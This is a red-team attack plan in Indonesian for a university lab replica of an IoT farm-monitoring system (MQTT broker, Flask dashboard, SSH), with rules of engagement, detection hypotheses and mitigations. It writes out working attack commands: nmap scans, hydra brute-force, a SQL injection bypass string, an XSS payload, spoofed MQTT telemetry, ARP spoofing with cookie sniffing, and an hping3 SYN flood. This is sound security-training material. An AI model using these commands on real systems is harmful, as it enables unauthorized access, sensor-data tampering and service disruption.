# Attack Plan Fase 2 — Red Team

**Target:** `target-server` (`192.168.50.20` aktual pada intnet `dmz`; rancangan awal `192.168.56.20`) — **hanya replika lab**
**Aplikasi target:** broker MQTT (`8883` TLS / `1883` localhost-only) + web dashboard/API monitoring KALTA FARM (ESP32-S3; PPM/TDS, suhu, pH, level, status pompa)
**Periode eksekusi:** Minggu 10 (eksekusi RT-01/RT-02/RT-03); bukti lengkap untuk Vulnerability Assessment Report Minggu 11
**Pemilik:** Red Team (Attacker — Kali Linux `192.168.50.10`)
**Status:** **AKTIF (Diperbarui 2026-11-29)** — RT-01, RT-02, RT-03 telah dieksekusi pada baseline dan dimitigasi penuh; menunggu verifikasi ulang Tahap 5 manual dari Kali (lihat `docs/purple-team-log.md`)
**Persetujuan:** Lead «...», Blue Team «...», Dosen/Asisten «...»

> **Peringatan:** dokumen ini hanya untuk lab terisolasi `192.168.56.0/24`. Dilarang menjalankan perintah apa pun ke sistem IoT asli, jaringan kampus, atau internet publik. Setiap eksekusi dikoordinasikan dengan Blue Team.

---

## 1. Rules of Engagement (RoE)

| Aturan | Ketentuan |
|---|---|
| **Scope** | Hanya `192.168.56.10` (attacker) → `192.168.56.20` (target). SO `192.168.56.30` hanya monitoring, tidak diserang. |
| **Out of scope** | Sistem produksi/Mitra, perangkat sensor fisik, jaringan kampus, internet, VM lain. |
| **Data** | Hanya data dummy. Tidak boleh mengeksfiltrasi data nyata. |
| **Waktu** | Eksekusi dijadwalkan; Blue Team diberi tahu sebelum setiap skenario. |
| **Batas dampak** | DoS maksimal 1 skenario, durasi ≤30 detik, dihentikan jika layanan tidak stabil. |
| **Snapshot** | Snapshot `pre-attack` sebelum eksekusi; rollback jika target rusak. |
| **Bukti** | Screenshot + timestamp + command + output. Sanitasi kredensial. |
| **Etika** | Tidak ada backdoor permanen, tidak ada penghapusan data, tidak ada serangan ke pihak ketiga. |
| **Stop condition** | Target hang >2 menit, data nyata terlihat, atau instruksi dosen/Blue untuk berhenti. |

---

## 2. Scope teknis

| Komponen | Detail |
|---|---|
| Target IP | `192.168.56.20` |
| OS target | Ubuntu Server 22.04 LTS |
| Web server | Nginx `:80` (redirect) / `:443` (TLS) |
| MQTT broker | Mosquitto `:1883` (baseline) / `:8883` TLS (hardened) |
| Backend/bridge | Python `mqtt_bridge.py`; Flask/Gunicorn `127.0.0.1:8080` |
| Database | PostgreSQL `127.0.0.1:5432` |
| SSH | `:22` sebelum hardening / `:2222` sesudah (opsional) |
| Endpoint utama | `/login`, `/dashboard`, `/api/v1/*`, MQTT `kaltafarm/#` |
| Data | Dummy device `kaltafarm-01`: `node-ppm`, `node-suhu`, `node-ph`, `node-level` + `device_state` |
| Attacker | Kali Linux `192.168.56.10` |
| Monitoring | Security Onion `192.168.56.30` |

---

## 3. Pre-assessment findings (dasar pemilihan skenario)

Temuan awal dari desain replika dan konfigurasi baseline. **Ini hipotesis yang harus divalidasi saat eksekusi**, bukan klaim sudah dieksploitasi.

| ID | Temuan | Bukti/konteks | Skenario |
|---|---|---|---|
| F1 | Password admin default `admin123` | `replica/templates/login.html`, `.env.example` | RT-02 |
| F2 | SSH password auth aktif (default Ubuntu) | baseline `sshd_config` | RT-02 |
| F3 | UFW belum aktif saat baseline | `ufw status` | RT-01 |
| F4 | HTTP sebelum TLS dikonfigurasi | Nginx belum punya server 443 | RT-04 |
| F5 | **MQTT anonim + plaintext 1883** | `mosquitto/kalta-baseline.conf` | **RT-03** |
| F6 | App quick start memakai user DB owner | `replica/README.md` | RT-03/C4 |
| F7 | Login memakai CSRF token | `replica/app.py` | RT-02 (kontrol positif) |
| F8 | Query memakai SQLAlchemy ORM | `replica/app.py` | RT-03 (kontrol positif) |
| F9 | Tidak ada rate limit di level Flask | `replica/app.py` | RT-02/RT-05 |
| F10 | Satu API key global untuk fallback HTTP | `replica/app.py` (`DEVICE_API_KEY`) | RT-03 |
| F11 | Setpoint hanya owner; petani read-only | `replica/app.py` | RT-03 (kontrol positif) |

**Implikasi:** serangan yang paling relevan adalah **MQTT topic hijack/spoofing** (F5), **credential attack** (F1/F2), **telemetry spoofing via HTTP fallback** (F10), **sniffing MQTT/HTTP plaintext** (F4/F5), dan **recon** (F3). SQLi/XSS/IDOR tetap diuji untuk membuktikan apakah F7/F8/F11 benar-benar efektif — hasil negatif juga temuan yang valid.

---

## 4. Ringkasan skenario

| ID | Kategori | Teknik | Tools | Target | Ekspektasi awal | Mitigasi utama |
|---|---|---|---|---|---|---|
| **RT-01** | Reconnaissance | Port/service/OS scan + HTTP enumeration | Nmap, WhatWeb, curl | `192.168.56.20` | 22/80 terbuka; 8080/5432 tertutup | B1, B2, B3, A3 |
| **RT-02** | Exploitation | Brute-force / default credential | Hydra, Burp Intruder | SSH 22/2222, `/login` | `admin123` berhasil; SSH password lemah | A1, A2, A4, B4, C3 |
| **RT-03** | Web/API/Protokol IoT | SQLi, XSS, IDOR, **MQTT topic hijack/spoofing**, telemetry spoofing | Burp Suite, OWASP ZAP, sqlmap, `mosquitto_pub/sub`, MQTT Explorer | `/login`, `/api/v1/*`, `kaltafarm/#` | MQTT anonim → data palsu diterima dashboard | C1, C2, C4, B4, C6 |
| **RT-04** | Layer 2 | ARP spoofing + sniffing MQTT/HTTP | Ettercap/Bettercap, Wireshark | LAN lab | Kredensial/topic MQTT plaintext tertangkap | C6, C2, segmentasi |
| **RT-05** *(cadangan)* | Availability (maks. 1) | SYN flood / Slowloris terkontrol | hping3, Slowloris | `443`/`80` | Layanan melambat | B1, C3, SYN cookies |

**Keragaman:** 4 kategori non-DoS + 1 DoS cadangan. Memenuhi minimal 3 skenario dari ≥2 kategori, dan DoS bukan satu-satunya.

---

## 5. Detail skenario

### RT-01 — Reconnaissance: pemetaan permukaan serang

| Field | Isi |
|---|---|
| **Tujuan** | Identifikasi host hidup, port, versi service, teknologi web, dan banner |
| **Kategori** | Reconnaissance |
| **MITRE ATT&CK** | T1595 (Active Scanning), T1046 (Network Service Discovery) |
| **Tools** | `nmap`, `whatweb`, `curl`, `Wireshark` |
| **Target** | `192.168.56.20` |
| **Prasyarat** | Attacker dapat menjangkau target; SO merekam traffic |
| **Relevansi** | Port/versi yang terungkap menentukan teknik RT-02/RT-03. Di sistem asli, port DB atau `/api` yang terbuka adalah temuan kritis. |

```bash
# 1. Host discovery
nmap -sn 192.168.56.0/24

# 2. Full TCP scan + versi + OS
sudo nmap -sS -sV -O -p- --min-rate 1000 \
  -oA docs/redteam/evidence/RT01_nmap_full 192.168.56.20

# 3. Enumerasi HTTP/SSH
nmap -sV -p 22,80,443,8080,5432 \
  --script=banner,http-title,http-headers,http-methods,ssh-auth-methods \
  192.168.56.20

whatweb -a 3 https://192.168.56.20 --no-errors
curl -sk -I https://192.168.56.20/
curl -sk https://192.168.56.20/health

# 4. Capture untuk analisis
sudo tcpdump -i eth0 -nn -w docs/redteam/evidence/RT01_scan.pcap
```

**Hasil yang diharapkan (baseline):**
- 22/tcp (SSH), 80/tcp (redirect), 443/tcp (Nginx/Flask) terlihat.
- 8080/5432 **tidak** terlihat jika bind localhost.
- Versi OpenSSH, Nginx, dan teknologi Flask teridentifikasi (header `Server` jika tidak dimatikan).
- `http-methods` menunjukkan method yang diizinkan.

**Hipotesis deteksi Blue Team:**
- Zeek `conn.log`: banyak SYN dari `.10` ke banyak port.
- Suricata: alert scan (`ET SCAN`).
- SO Hunt: `event.dataset: zeek.conn and source.ip: 192.168.56.10`.

**Setelah hardening:** hanya SSH yang dipakai (22 atau 2222), 80, 443, dan 8883 yang terlihat; port internal tetap tertutup.

**Bukti:** `RT01_nmap_full.*`, `RT01_whatweb.png`, `RT01_scan.pcap`, screenshot SO.

---

### RT-02 — Exploitation: default credential & brute-force

| Field | Isi |
|---|---|
| **Tujuan** | Menguji ketahanan login dashboard dan SSH terhadap password lemah/default |
| **Kategori** | Exploitation / Akses |
| **MITRE ATT&CK** | T1110.001 (Password Guessing), T1078 (Valid Accounts) |
| **Tools** | `hydra`, `nmap --script ssh-brute`, Burp Suite Intruder, `curl` |
| **Target** | SSH `192.168.56.20:22` (atau `:2222`), `https://192.168.56.20/login` |
| **Prasyarat** | Username valid diketahui/ditebak (`admin`, `operator`) |
| **Relevansi** | Dashboard admin adalah aset paling berharga; default `admin123` adalah temuan F1. |

**Langkah:**
```bash
# 1. Coba default credential secara manual (paling cepat)
curl -sk -c /tmp/c.txt https://192.168.56.20/login > /tmp/login.html
CSRF=$(grep -oP 'name="_csrf" value="\K[^"]+' /tmp/login.html)
curl -sk -b /tmp/c.txt -c /tmp/c.txt -X POST https://192.168.56.20/login \
  --data-urlencode "username=admin" \
  --data-urlencode "password=admin123" \
  --data-urlencode "_csrf=$CSRF" -i

# 2. Wordlist kecil khusus lab (JANGAN rockyou penuh)
cat > docs/redteam/evidence/passlist_lab.txt <<'EOF'
admin
password
123456
admin123
iot12345
qwerty
letmein
EOF

# 3. SSH brute-force
hydra -l admin -P docs/redteam/evidence/passlist_lab.txt \
  -t 4 -f ssh://192.168.56.20:22

# 4. NSE alternatif
nmap -p 22 --script ssh-brute \
  --script-args userdb=users.txt,passdb=docs/redteam/evidence/passlist_lab.txt \
  192.168.56.20
```

**Catatan CSRF:** form login memakai token CSRF. Hydra `http-post-form` biasa akan gagal karena token berubah. Gunakan salah satu:
- Burp Intruder + macro untuk GET `/login` (ambil token + cookie) lalu POST;
- skrip Python `requests.Session()` yang mengambil token setiap percobaan;
- fokuskan brute-force ke SSH, lalu uji default credential dashboard secara manual.

**Hasil yang diharapkan:**
- **Baseline:** `admin/admin123` berhasil → akses dashboard.
- **Setelah hardening:** default gagal; SSH key-only; fail2ban mem-ban IP; `/login` mengembalikan 429 setelah beberapa percobaan.

**Hipotesis deteksi Blue Team:**
- `/var/log/auth.log`: `Failed password` berulang; fail2ban banned.
- `journalctl -u iot-dashboard`: `login failed user=...`.
- Nginx access log: banyak POST `/login` 401/429.
- SO: korelasi banyak koneksi SSH/HTTP.

**Bukti:** `RT02_default_login.png`, `RT02_hydra_ssh.png`, `RT02_authlog.png`, `RT02_fail2ban_ban.png`, `RT02_http_429.png`.

---

### RT-03 — Web/API/Protokol IoT: SQLi, XSS, IDOR, MQTT hijack/spoofing

| Field | Isi |
|---|---|
| **Tujuan** | Menguji validasi input, otorisasi, integritas data sensor, dan keamanan topic MQTT |
| **Kategori** | Web/API/Protokol IoT |
| **MITRE ATT&CK** | T1190 (Exploit Public-Facing Application), T1059.007 (JavaScript), T1071.001 (Web Protocols), T0836 (Modify Parameter), T1557 (Adversary-in-the-Middle) |
| **Tools** | Burp Suite Community, OWASP ZAP, `sqlmap`, `curl`, `mosquitto_pub`, `mosquitto_sub`, MQTT Explorer |
| **Target** | `/login`, `/api/v1/readings`, `/api/v1/setpoints`, `/api/v1/telemetry`, MQTT `kaltafarm/#` |
| **Prasyarat** | Sesi login atau API key (bisa dari RT-02/RT-04); untuk MQTT baseline tidak perlu kredensial |
| **Relevansi** | Data PPM/suhu/pH/level dipakai untuk keputusan dosing. Jika penyerang bisa publish telemetry palsu atau mencuri setpoint, dashboard/pompa mengambil keputusan salah. |

**Test case 1 — SQL injection**
```bash
# Login bypass
# Di Burp/ZAP: username = ' OR '1'='1' -- , password = x
# Atau via curl (ambil CSRF dulu):
CSRF=$(curl -sk -c /tmp/c.txt https://192.168.56.20/login | grep -oP 'name="_csrf" value="\K[^"]+')
curl -sk -b /tmp/c.txt -c /tmp/c.txt -X POST https://192.168.56.20/login \
  --data-urlencode "username=' OR '1'='1' -- " \
  --data-urlencode "password=x" \
  --data-urlencode "_csrf=$CSRF" -i

# SQLi pada filter node (jika ada query string yang tidak divalidasi)
sqlmap -u "https://192.168.56.20/api/v1/readings?node=node-ppm" \
  --cookie="session=..." --batch --level=2 --risk=1
```
**Ekspektasi:** Flask memakai SQLAlchemy ORM → parameterized query, sehingga SQLi **gagal**. Jika berhasil, itu temuan kritis (F8 tidak berlaku).

**Test case 2 — XSS**
```bash
# Ambil CSRF lalu kirim payload di username; halaman login tidak merefleksikan input.
CSRF=$(curl -sk -c /tmp/xss.txt https://192.168.56.20/login | grep -oP 'name="_csrf" value="\K[^"]+')
curl -sk -b /tmp/xss.txt -c /tmp/xss.txt -X POST https://192.168.56.20/login \
  --data-urlencode "username=<script>alert(1)</script>" \
  --data-urlencode "password=x" \
  --data-urlencode "_csrf=$CSRF" -i
```
**Ekspektasi:** Jinja autoescape → payload ter-escape atau tidak direfleksikan sama sekali, bukan XSS. Jika ada `|safe`, itu temuan.

**Test case 3 — IDOR / broken access control**
```bash
# Tanpa login
curl -sk -i https://192.168.56.20/api/v1/readings?node=node-ppm
curl -sk -i https://192.168.56.20/api/v1/nodes

# Dengan sesi petani (read-only)
# Coba akses data node lain / endpoint admin / ubah setpoint
```
**Ekspektasi:** `/dashboard` tanpa sesi → redirect ke login; endpoint `/api/*` tanpa sesi → `401` JSON; data hanya untuk user terautentikasi. Jika ada endpoint admin tanpa role check, catat sebagai temuan. Uji juga BOLA/IDOR setpoint: login `petani`, lalu `POST /api/v1/setpoints` → harus `403`.

**Test case 4 — MQTT topic hijack / spoofing (paling relevan)**

```bash
# 1. Baseline: anonymous subscribe ke semua topic
timeout 10 mosquitto_sub -h 192.168.56.20 -t 'kaltafarm/#' -v

# 2. Baseline: publish telemetry palsu untuk device
mosquitto_pub -h 192.168.56.20 \
  -t kaltafarm/kaltafarm-01/telemetry \
  -m '{"device_id":"kaltafarm-01","ppm":700,"ph":6.5,"suhu":27,"level":72.5,"pump_status":"idle","ts":"2026-10-25T10:00:00Z"}'

# 3. Publish nilai ekstrem (harus ditolak bridge jika validasi C2 aktif)
mosquitto_pub -h 192.168.56.20 \
  -t kaltafarm/kaltafarm-01/telemetry \
  -m '{"device_id":"kaltafarm-01","ppm":9999,"ph":99,"suhu":99,"level":999}'

# 4. Coba topic device lain dengan kredensial device (harus ditolak ACL setelah hardening)
mosquitto_pub -h 192.168.56.20 -p 8883 --cafile ca.crt \
  -u kalta-device-01 -P '...' \
  -t kaltafarm/kaltafarm-02/telemetry -m '{}'

# 5. Setelah hardening: TLS + kredensial read-only
mosquitto_sub -h 192.168.56.20 -p 8883 --cafile ca.crt \
  -u kalta-dashboard -P '...' -t 'kaltafarm/#' -v
```
**Ekspektasi:**
- **Baseline:** anonymous subscribe/publish berhasil; nilai valid mengubah dashboard; nilai ekstrem ditolak bridge (log `rejected`, bukan HTTP 422).
- **Setelah hardening:** anonymous ditolak; device hanya bisa publish topic miliknya; dashboard hanya read; 1883 tertutup dari lab; 8883 memakai TLS.

**Test case 5 — Telemetry spoofing via HTTP fallback**
```bash
# Tanpa API key (harus 401)
curl -sk -X POST https://192.168.56.20/api/v1/telemetry \
  -H 'Content-Type: application/json' \
  -d '{"node_code":"node-ppm","value":650}'

# Dengan API key yang bocor/default (nilai valid harus 201 sebelum hardening)
curl -sk -X POST https://192.168.56.20/api/v1/telemetry \
  -H "X-API-Key: $DEVICE_API_KEY" \
  -H 'Content-Type: application/json' \
  -d '{"node_code":"node-suhu","value":31.9}'

# Nilai di luar range (harus 422)
curl -sk -X POST https://192.168.56.20/api/v1/telemetry \
  -H "X-API-Key: $DEVICE_API_KEY" \
  -H 'Content-Type: application/json' \
  -d '{"node_code":"node-ph","value":99}'
```
**Ekspektasi:** tanpa key 401; dengan key valid 201; di luar range 422. Jika key global bocor (mis. via RT-04/ARP), penyerang bisa mengirim data palsu untuk **semua node**.

**Hipotesis deteksi Blue Team:**
- `journalctl -u mosquitto`: koneksi anonim, publish/subscribe dari IP attacker.
- `journalctl -u kalta-mqtt-bridge`: `telemetry ... rejected=...` atau lonjakan data.
- Nginx `iot_access.log`: POST `/api/v1/telemetry` dari IP attacker, status 201/401/422.
- `journalctl -u iot-dashboard`: `telemetry node=... value=...`, 403 setpoint.
- SO: `zeek.mqtt` connect/publish/subscribe, HTTP request metadata, lonjakan request.
- Dashboard: nilai tidak wajar (99.9°C / 9999 ppm) — deteksi aplikasi.

**Mitigasi:** C2 (MQTT auth/ACL + validasi + otorisasi), C1 (secret di env/rotasi), C4 (DB least privilege), B4 (hapus default credential), C6 (TLS MQTT/HTTPS), C5 (logging).

**Bukti:** `RT03_sqli.png`, `RT03_xss.png`, `RT03_idor.png`, `RT03_mqtt_anon_sub.png`, `RT03_mqtt_spoof.png`, `RT03_mqtt_acl_denied.png`, `RT03_telemetry_spoof.png`, `RT03_http_log.png`, `RT03_mosquitto_log.png`.

---

### RT-04 — Layer 2: ARP spoofing + sniffing

| Field | Isi |
|---|---|
| **Tujuan** | Menunjukkan risiko MQTT/HTTP plaintext dan validasi mitigasi TLS |
| **Kategori** | Layer 2 / Jaringan Lokal |
| **MITRE ATT&CK** | T1557.002 (ARP Cache Poisoning), T1040 (Network Sniffing) |
| **Tools** | `ettercap`, `bettercap`, `arpspoof`, `Wireshark`, `tcpdump`, `mosquitto_sub` |
| **Target** | LAN `192.168.56.0/24`; korban `.20` dan gateway `.1` |
| **Prasyarat** | Attacker di segmen yang sama; IP forwarding |
| **Relevansi** | Sebelum TLS, session cookie dashboard, kredensial MQTT, dan payload telemetry bisa tertangkap. |

```bash
# Opsi A — arpspoof
sudo sysctl -w net.ipv4.ip_forward=1
sudo arpspoof -i eth0 -t 192.168.56.20 192.168.56.1 &
sudo arpspoof -i eth0 -t 192.168.56.1 192.168.56.20 &
sudo tcpdump -i eth0 -A 'tcp port 80 or tcp port 1883 or tcp port 8080' \
  -w docs/redteam/evidence/RT04_sniff.pcap

# Opsi B — bettercap
sudo bettercap -iface eth0 -eval \
  "set arp.spoof.targets 192.168.56.20; arp.spoof on; net.sniff on"

# Hentikan setelah 30–60 detik
sudo kill %1 %2 2>/dev/null || true
sudo sysctl -w net.ipv4.ip_forward=0
```

Analisis PCAP:
```bash
tshark -r docs/redteam/evidence/RT04_sniff.pcap \
  -Y 'http or mqtt' -T fields -e ip.src -e ip.dst -e http.cookie -e http.authorization -e mqtt.topic
```

**Hasil yang diharapkan:**
- **Baseline (HTTP/MQTT plaintext):** cookie sesi, kredensial MQTT (jika ada), topic, dan payload sensor terlihat.
- **Setelah TLS:** traffic 443/8883 terenkripsi; PCAP tidak menunjukkan plaintext.
- **Catatan:** hypervisor/virtual switch tertentu memblokir ARP spoofing. Jika gagal, catat sebagai **hasil negatif** + limitation — tetap temuan valid.

**Hipotesis deteksi Blue Team:**
- Zeek `arp.log`: perubahan MAC mapping.
- `arpwatch`/Suricata: duplicate IP/MAC.
- SO alert ARP spoofing; korelasi traffic anomali.

**Bukti:** `RT04_arp_poison.png`, `RT04_sniff.pcap`, `RT04_plaintext_redacted.png`, `RT04_zeek_arp.png`.

---

### RT-05 — Availability: SYN flood / Slowloris terkontrol (cadangan)

| Field | Isi |
|---|---|
| **Tujuan** | Menguji ketahanan layanan web terhadap DoS skala kecil |
| **Kategori** | Availability (maksimal 1 dari 3 skenario) |
| **MITRE ATT&CK** | T1498.001 (Direct Network Flood) |
| **Tools** | `hping3`, `slowloris` |
| **Target** | `192.168.56.20:443` atau `:80` |
| **Prasyarat** | Persetujuan dosen/Blue; snapshot; monitoring aktif |
| **Relevansi** | Dashboard monitoring harus tetap tersedia; DoS dapat menyembunyikan serangan lain. |

```bash
# Durasi dibatasi 30 detik
sudo timeout 30s hping3 -S --flood -p 443 192.168.56.20

# Pantau dari terminal lain
watch -n 1 'ss -s; curl -sk -o /dev/null -w "%{http_code} %{time_total}\n" https://192.168.56.20/health'
```

**Hasil yang diharapkan:**
- **Baseline:** latensi naik / timeout sementara; CPU target naik.
- **Setelah hardening:** SYN cookies + rate limit + fail2ban mengurangi dampak; layanan tetap merespons.

**Hipotesis deteksi Blue Team:** Suricata flood alert, Zeek connection spike, Nginx 503/429, SO anomaly.

**Bukti:** `RT05_hping3.png`, `RT05_latency.png`, `RT05_suricata.png`.

> Hanya dijalankan jika diizinkan. Jika waktu terbatas, cukup rencanakan dan jelaskan sebagai cadangan.

---

## 6. Matriks serangan → kontrol

| Skenario | Kontrol yang harus mencegah/mendeteksi | Sumber deteksi | Tahap Purple Loop |
|---|---|---|---|
| RT-01 | B1, B2, B3, A3 | Zeek conn, Suricata scan | 1→2→3 |
| RT-02 | A1, A2, A4, B4, C3 | auth.log, fail2ban, Nginx 401/429 | 1→2→3→4→5 |
| RT-03 | C1, C2, C4, B4, C5, C6 | Mosquitto log, bridge journal, Nginx access, SO MQTT/HTTP | 1→2→3→4→5 |
| RT-04 | C6, C2, segmentasi, C5 | Zeek ARP, arpwatch, Suricata | 1→2→3→4→5 |
| RT-05 | B1, C3, SYN cookies | Suricata, Zeek, Nginx | 1→2→3→4→5 |

**Aturan bukti:** setiap skenario yang **berhasil** di Tahap 1 harus **gagal atau terdeteksi** di Tahap 5. Jika masih berhasil, catat sebagai **residual risk** dan rencanakan kontrol lanjutan — jangan memalsukan hasil.

---

## 7. Jadwal eksekusi (Minggu 10)

| Hari | Skenario | Persiapan | Output |
|---|---|---|---|
| 1 | RT-01 | Snapshot, SO aktif, nmap | `RT01_*`, catatan deteksi |
| 2 | RT-02 | Wordlist kecil, akun lab | `RT02_*`, status fail2ban |
| 3 | RT-03 | Sesi login, API key, mosquitto clients, Burp/ZAP | `RT03_*`, bukti validasi MQTT/Web |
| 4 | RT-04 | IP forwarding, tool ARP | `RT04_*`, PCAP |
| 5 | RT-05 (jika disetujui) + rekap | Monitoring ekstra | `RT05_*`, summary |

**Koordinasi:** kirim `[ATTACK START] RT-xx HH:MM` dan `[ATTACK END]` ke Blue Team; sinkronkan timestamp dengan SO.

---

## 8. Kriteria sukses

- [ ] Minimal 4 skenario dari 4 kategori berbeda (non-DoS) + 1 DoS cadangan.
- [ ] Setiap skenario punya command, output, timestamp, dan screenshot.
- [ ] Setiap skenario punya hipotesis deteksi yang bisa diuji di SO.
- [ ] Setiap skenario dipetakan ke kontrol hardening.
- [ ] Tidak ada sistem di luar lab yang tersentuh.
- [ ] Semua temuan masuk `docs/purple-team-log.md` dan Vulnerability Assessment Report Minggu 11.

---

## 9. Catatan etika

Dokumen ini untuk pembelajaran di lab yang disediakan. Teknik di dalamnya **tidak boleh** digunakan terhadap sistem tanpa izin tertulis. Jika menemukan kerentanan pada sistem nyata di luar lab, laporkan secara bertanggung jawab kepada dosen/pembimbing — jangan dieksploitasi.
